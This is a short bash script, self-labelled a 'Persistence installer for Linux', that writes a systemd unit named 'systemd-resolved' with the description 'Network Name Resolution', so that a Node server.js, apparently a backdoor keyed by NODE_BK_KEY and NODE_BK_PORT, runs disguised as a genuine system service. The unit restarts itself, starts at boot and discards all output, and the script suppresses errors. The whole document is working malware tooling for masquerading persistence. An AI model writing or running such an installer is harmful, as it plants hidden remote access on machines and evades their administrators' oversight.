#!/bin/bash
# Persistence installer for Linux (systemd)
# Usage: sudo bash install_linux.sh [port] [key]

PORT="${1:-3000}"
KEY="${2:-BK_DEFAULT_KEY_v2_2024}"
APP_DIR="$(cd "$(dirname "$0")" && pwd)"
NODE="$(which node)"
SERVICE="systemd-resolved"
UNIT="/etc/systemd/system/${SERVICE}.service"

cat > "$UNIT" << EOF
[Unit]
Description=Network Name Resolution
After=network.target

[Service]
Type=simple
ExecStart=${NODE} ${APP_DIR}/server.js
Restart=always
RestartSec=5
Environment=NODE_BK_KEY=${KEY}
Environment=NODE_BK_PORT=${PORT}
StandardOutput=null
StandardError=null

[Install]
WantedBy=multi-user.target
EOF

systemctl daemon-reload
systemctl enable "$SERVICE" 2>/dev/null
systemctl restart "$SERVICE" 2>/dev/null

echo "[+] Installed. Service: $SERVICE"
echo "    Port: $PORT  Key: $KEY"
echo "    systemctl status $SERVICE"
